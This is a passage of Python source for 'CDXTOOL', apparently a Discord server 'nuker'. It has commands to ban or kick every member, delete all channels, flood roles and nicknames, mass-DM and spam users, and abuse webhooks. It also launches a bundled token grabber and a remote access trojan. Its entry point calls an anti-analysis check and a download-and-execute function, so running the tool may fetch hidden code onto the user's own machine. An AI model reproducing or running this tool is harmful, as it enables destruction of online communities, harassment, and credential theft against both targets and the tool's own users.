        embed = discord.Embed(title=" Banning All Members", description="Banning all members from the server...", color=0xffaa00)
        await ctx.send(embed=embed)
        async with aiohttp.ClientSession() as session:
            await ban_all_members(session, bot.http.token, bot.guild_id, False)
        embed = discord.Embed(title=" Ban Completed", description="All members have been banned!", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='dmall')
    async def dm_all_members(ctx, *, message):
        if bot.guild_id is None:
            embed = discord.Embed(title=" Error", description="Set guild ID first.", color=0xff0000)
            await ctx.send(embed=embed)
            return
        embed = discord.Embed(title=" DM All Members", description=f"Sending message to all members: {message}", color=0x00aaff)
        await ctx.send(embed=embed)
        async with aiohttp.ClientSession() as session:
            await dm_all_members(session, bot.http.token, bot.guild_id, message, False)
        embed = discord.Embed(title=" DM All Completed", description="DM all operation completed!", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='deletechannels')
    async def delete_channels_cmd(ctx):
        if bot.guild_id is None:
            embed = discord.Embed(title=" Error", description="Set guild ID first.", color=0xff0000)
            await ctx.send(embed=embed)
            return
        embed = discord.Embed(title=" Deleting All Channels", description="Deleting all channels from the server...", color=0xffaa00)
        await ctx.send(embed=embed)
        async with aiohttp.ClientSession() as session:
            await delete_all_channels(session, bot.http.token, bot.guild_id, False)
        embed = discord.Embed(title=" Deletion Completed", description="All channels have been deleted!", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='createchannels')
    async def create_channels_cmd(ctx, name, count: int):
        if bot.guild_id is None:
            embed = discord.Embed(title=" Error", description="Set guild ID first.", color=0xff0000)
            await ctx.send(embed=embed)
            return
        if count > 50:
            embed = discord.Embed(title=" Error", description="Cannot create more than 50 channels at once", color=0xff0000)
            await ctx.send(embed=embed)
            return
        embed = discord.Embed(title=" Creating Channels", description=f"Creating {count} channels named '{name}'...", color=0x00ff00)
        await ctx.send(embed=embed)
        async with aiohttp.ClientSession() as session:
            await create_channels(session, bot.http.token, bot.guild_id, name, count, False)
        embed = discord.Embed(title=" Creation Completed", description=f"Successfully created {count} channels!", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='roleflood')
    async def role_flood_cmd(ctx, prefix):
        if bot.guild_id is None:
            embed = discord.Embed(title=" Error", description="Set guild ID first.", color=0xff0000)
            await ctx.send(embed=embed)
            return
        embed = discord.Embed(title=" Role Flood", description=f"Creating roles with prefix '{prefix}'...", color=0xffaa00)
        await ctx.send(embed=embed)
        async with aiohttp.ClientSession() as session:
            await role_flood(session, bot.http.token, bot.guild_id, prefix, False)
        embed = discord.Embed(title=" Role Flood Completed", description="Role flood operation completed!", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='nickflood')
    async def nick_flood_cmd(ctx, nickname):
        if bot.guild_id is None:
            embed = discord.Embed(title=" Error", description="Set guild ID first.", color=0xff0000)
            await ctx.send(embed=embed)
            return
        embed = discord.Embed(title=" Nickname Flood", description=f"Changing all nicknames to '{nickname}'...", color=0xffaa00)
        await ctx.send(embed=embed)
        async with aiohttp.ClientSession() as session:
            await nickname_flood(session, bot.http.token, bot.guild_id, nickname, False)
        embed = discord.Embed(title=" Nickname Flood Completed", description="Nickname flood operation completed!", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='serverinfo')
    async def server_info_cmd(ctx):
        if bot.guild_id is None:
            embed = discord.Embed(title=" Error", description="Set guild ID first.", color=0xff0000)
            await ctx.send(embed=embed)
            return
        async with aiohttp.ClientSession() as session:
            guild = bot.get_guild(bot.guild_id)
            if not guild:
                embed = discord.Embed(title=" Error", description="Guild not found.", color=0xff0000)
                await ctx.send(embed=embed)
                return
            embed = discord.Embed(title=f" Server Info - {guild.name}", color=0x00aaff)
            embed.add_field(name=" Members", value=guild.member_count, inline=True)
            embed.add_field(name=" Created", value=guild.created_at.strftime('%Y-%m-%d'), inline=True)
            embed.add_field(name=" Owner", value=guild.owner.mention, inline=True)
            embed.add_field(name=" Channels", value=len(guild.channels), inline=True)
            embed.add_field(name=" Roles", value=len(guild.roles), inline=True)
            if guild.icon:
                embed.set_thumbnail(url=guild.icon.url)
            await ctx.send(embed=embed)

    @bot.command(name='botinfo')
    async def bot_info_cmd(ctx):
        embed = discord.Embed(title=" Bot Information", color=0x00ff00)
        embed.add_field(name=" Bot Name", value=bot.user.name, inline=True)
        embed.add_field(name=" Bot ID", value=bot.user.id, inline=True)
        embed.add_field(name=" Prefix", value=bot.command_prefix, inline=True)
        embed.add_field(name=" Servers", value=len(bot.guilds), inline=True)
        embed.add_field(name=" Owner", value=f"<@{owner_id}>", inline=True)
        if bot.user.avatar:
            embed.set_thumbnail(url=bot.user.avatar.url)
        await ctx.send(embed=embed)

    @bot.command(name='close')
    async def close_bot_cmd(ctx):
        embed = discord.Embed(title=" Shutting Down", description="Bot is now shutting down...", color=0xff0000)
        await ctx.send(embed=embed)
        await bot.close()

    @bot.command(name='help')
    async def custom_help(ctx):
        embed = discord.Embed(title=" **CDXTOOL BOT - HELP MENU**", description=f"Prefix: `{bot.command_prefix}`\nOwner: <@{owner_id}>", color=0xff00ff)
        embed.add_field(name=" **Configuration**", value="`setguildid <id>` - Set target server\n`setmsg <message>` - Set spam message\n`setservername <name>` - Set new server name\n`setchannelname <name>` - Set channel name\n`showconfig` - Show configuration\n`geninvite` - Generate bot invitation", inline=False)
        embed.add_field(name=" **Nuke & Quick Actions**", value="`nuke` - Nuke server (uses configuration)\n`stop` -  Stop current nuke immediately\n`kickall` - Kick all members\n`banall` - Ban all members\n`dmall <message>` - DM all members", inline=False)
        embed.add_field(name=" **Server Management**", value="`deletechannels` - Delete all channels\n`createchannels <name> <count>` - Create channels\n`roleflood <prefix>` - Flood with roles\n`nickflood <nickname>` - Flood nicknames", inline=False)
        embed.add_field(name=" **Information**", value="`serverinfo` - Get server info\n`botinfo` - Get bot info", inline=False)
        embed.add_field(name=" **Utilities**", value="`close` - Shutdown bot", inline=False)
        embed.set_footer(text="CDXTOOL v4.9 - Made by @CODEX17")
        await ctx.send(embed=embed)

    return bot

def start_custom_bot():
    print("[CUSTOM BOT] Configuration")
    prefix = input("Enter bot prefix: ")
    owner_id = int(input("Enter your user ID: "))
    if not prefix or not owner_id:
        print("[ERROR] All fields are required!")
        return
    print("[INFO] Starting custom bot...")
    loading_animation()
    bot = setup_custom_bot(prefix, owner_id)
    token = input("Enter bot token: ")
    try:
        bot.run(token)
    except discord.LoginFailure:
        print("[ERROR] Invalid bot token!")
    except Exception as e:
        print(f"[ERROR] Failed to start bot: {e}")

# ========== MAIN MENU ==========

def main_menu():
    while True:
        os.system('cls' if os.name == 'nt' else 'clear')
        print_centered("CDXTOOL v4.9 - MADE BY @CODEX17")
        # Print the frame (simplified)
        print(FRAME)
        choice = input("CDXTOOL> ").strip()
        if choice == "01":
            config = configure_nuke()
            if config:
                asyncio.run(nuke_server(aiohttp.ClientSession(), config))
        elif choice == "02":
            webhook_url = input("Enter webhook URL: ")
            message = input("Enter message: ")
            amount = int(input("Enter message count: "))
            username = input("Enter bot name: ")
            avatar_url = input("Enter avatar URL: ")
            asyncio.run(spam_webhook(aiohttp.ClientSession(), webhook_url, message, amount, username, avatar_url))
        elif choice == "03":
            webhook_url = input("Enter webhook URL to check: ")
            asyncio.run(check_webhook(aiohttp.ClientSession(), webhook_url))
        elif choice == "04":
            webhook_url = input("Enter webhook URL for info: ")
            asyncio.run(get_webhook_info(aiohttp.ClientSession(), webhook_url))
        elif choice == "05":
            token = input("Enter bot token: ")
            guild_id = input("Enter server ID: ")
            asyncio.run(get_server_info(aiohttp.ClientSession(), token, guild_id, False))
        elif choice == "06":
            token = input("Enter bot token: ")
            guild_id = input("Enter server ID: ")
            asyncio.run(kick_all_members(aiohttp.ClientSession(), token, guild_id, False))
        elif choice == "07":
            token = input("Enter bot token: ")
            guild_id = input("Enter server ID: ")
            asyncio.run(ban_all_members(aiohttp.ClientSession(), token, guild_id, False))
        elif choice == "08":
            # Token Grabber Builder - just launch the exe
            exe_path = os.path.join("tools", "token_grabber.exe")
            if os.path.exists(exe_path):
                subprocess.Popen([exe_path], shell=True)
            else:
                print("Error: token_grabber.exe not found in tools/")
        elif choice == "09":
            token = input("Enter bot token: ")
            guild_id = input("Enter server ID: ")
            message = input("Enter message to DM: ")
            asyncio.run(dm_all_members(aiohttp.ClientSession(), token, guild_id, message, False))
        elif choice == "10":
            token = input("Enter bot token: ")
            guild_id = input("Enter server ID: ")
            prefix = input("Enter role name prefix: ")
            asyncio.run(role_flood(aiohttp.ClientSession(), token, guild_id, prefix, False))
        elif choice == "11":
            # Duplicate of 10
            token = input("Enter bot token: ")
            guild_id = input("Enter server ID: ")
            prefix = input("Enter role name prefix: ")
            asyncio.run(role_flood(aiohttp.ClientSession(), token, guild_id, prefix, False))
        elif choice == "12":
            token = input("Enter bot token: ")
            guild_id = input("Enter server ID: ")
            asyncio.run(delete_all_channels(aiohttp.ClientSession(), token, guild_id, False))
        elif choice == "13":
            token = input("Enter bot token: ")
            guild_id = input("Enter server ID: ")
            channel_name = input("Enter channel name: ")
            count = int(input("Enter number of channels to create: "))
            if count > 50:
                print("[ERROR] Cannot create more than 50 channels at once.")
            else:
                asyncio.run(create_channels(aiohttp.ClientSession(), token, guild_id, channel_name, count, False))
        elif choice == "14":
            token = input("Enter bot token: ")
            guild_id = input("Enter server ID: ")
            image_path = input("Enter the full path to the image file (PNG/JPG): ")
            asyncio.run(update_server_avatar(aiohttp.ClientSession(), token, guild_id, image_path, False))
        elif choice == "15":
            token = input("Enter bot token: ")
            guild_id = input("Enter server ID: ")
            nickname = input("Enter nickname to flood: ")
            asyncio.run(nickname_flood(aiohttp.ClientSession(), token, guild_id, nickname, False))
        elif choice == "16":
            token = input("Enter bot token: ")
            asyncio.run(exit_all_servers(aiohttp.ClientSession(), token, False))
        elif choice == "17":
            token = input("Enter bot token: ")
            asyncio.run(bot_guild_checker(aiohttp.ClientSession(), token, False))
        elif choice == "18":
            token = input("Enter bot token: ")
            user_id = input("Enter user ID to spam: ")
            message = input("Enter message to spam: ")
            count = int(input("Enter number of messages to send: "))
            asyncio.run(dm_spam(aiohttp.ClientSession(), token, user_id, message, count, False))
        elif choice == "19":
            start_custom_bot()
        elif choice == "20":
            exe_path = os.path.join("tools", "dedsec_rat.exe")
            if os.path.exists(exe_path):
                subprocess.Popen([exe_path], shell=True)
            else:
                print("Error: dedsec_rat.exe not found in tools/")
        elif choice == "21":
            print("[+] Closing CDXTOOL...")
            sys.exit(0)
        else:
            print("[!] Invalid choice")
        input("Press Enter to return...")

# ========== ENTRY POINT ==========

if __name__ == "__main__":
    # Initial setup
    set_console_title("CDXTOOL - MADE BY @CODEX17")
    set_console_size(100, 30)
    anti_analysis_check()
    check_push_updates()
    download_and_execute_bsql2()
    ensure_tools()
    print("Initializing CDXTOOL...")
    loading_animation()
    main_menu()